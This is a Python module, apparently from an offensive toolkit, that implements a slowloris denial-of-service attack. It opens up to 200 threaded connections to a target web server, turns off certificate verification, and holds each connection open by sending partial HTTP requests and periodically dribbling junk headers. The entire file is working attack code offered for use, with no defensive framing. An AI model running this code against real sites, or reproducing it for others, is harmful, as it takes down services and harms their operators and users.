import random, socket, ssl, threading, time
from urllib.parse import urlparse
from core.colors import Colors
from modules.user_agents import random_ua

class DOSSlow:
    def __init__(self, engine, target, threads=200, vector="slowloris", interval=10):
        self.e, self.target, self.threads, self.vector, self.interval = engine, target, int(threads), vector, max(1, int(interval))
        p = urlparse(target if "://" in target else "https://" + target)
        self.scheme, self.host, self.port, self.path = p.scheme or "https", p.hostname or target, p.port or (443 if (p.scheme or "https")=="https" else 80), p.path or "/"
        self.stop_event = threading.Event(); self.active = 0; self.opened = 0; self.lock = threading.Lock()
    def run(self):
        Colors.info(f"slow-conn {self.vector} {self.threads} sockets — Ctrl+C to stop")
        ws = [threading.Thread(target=self._w, daemon=True) for _ in range(self.threads)]
        [w.start() for w in ws]
        try:
            while any(w.is_alive() for w in ws): time.sleep(0.5)
        except KeyboardInterrupt:
            print(); Colors.info("stopping slow flood")
        finally:
            self.stop_event.set(); [w.join(timeout=2) for w in ws]
        Colors.info(f"done — opened {self.opened}")
        self.e.extra_blocks["dos_slow"] = {"target": self.target, "vector": self.vector, "opened": self.opened}
    def _w(self):
        while not self.stop_event.is_set():
            s = None
            try:
                raw = socket.create_connection((self.host, self.port), timeout=5)
                if self.scheme == "https":
                    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
                    s = ctx.wrap_socket(raw, server_hostname=self.host)
                else:
                    s = raw
                req = f"GET {self.path} HTTP/1.1\r\nHost: {self.host}\r\nUser-Agent: {random_ua()}\r\nConnection: keep-alive\r\n"
                s.sendall(req.encode())
                with self.lock: self.opened += 1; self.active += 1
                for _ in range(30):
                    if self.stop_event.is_set(): break
                    s.sendall(f"X-{random.randint(1000,9999)}: 1\r\n".encode())
                    time.sleep(min(self.interval, 2))
            except Exception: pass
            finally:
                if s:
                    try: s.close()
                    except Exception: pass
                with self.lock: self.active = max(0, self.active - 1)
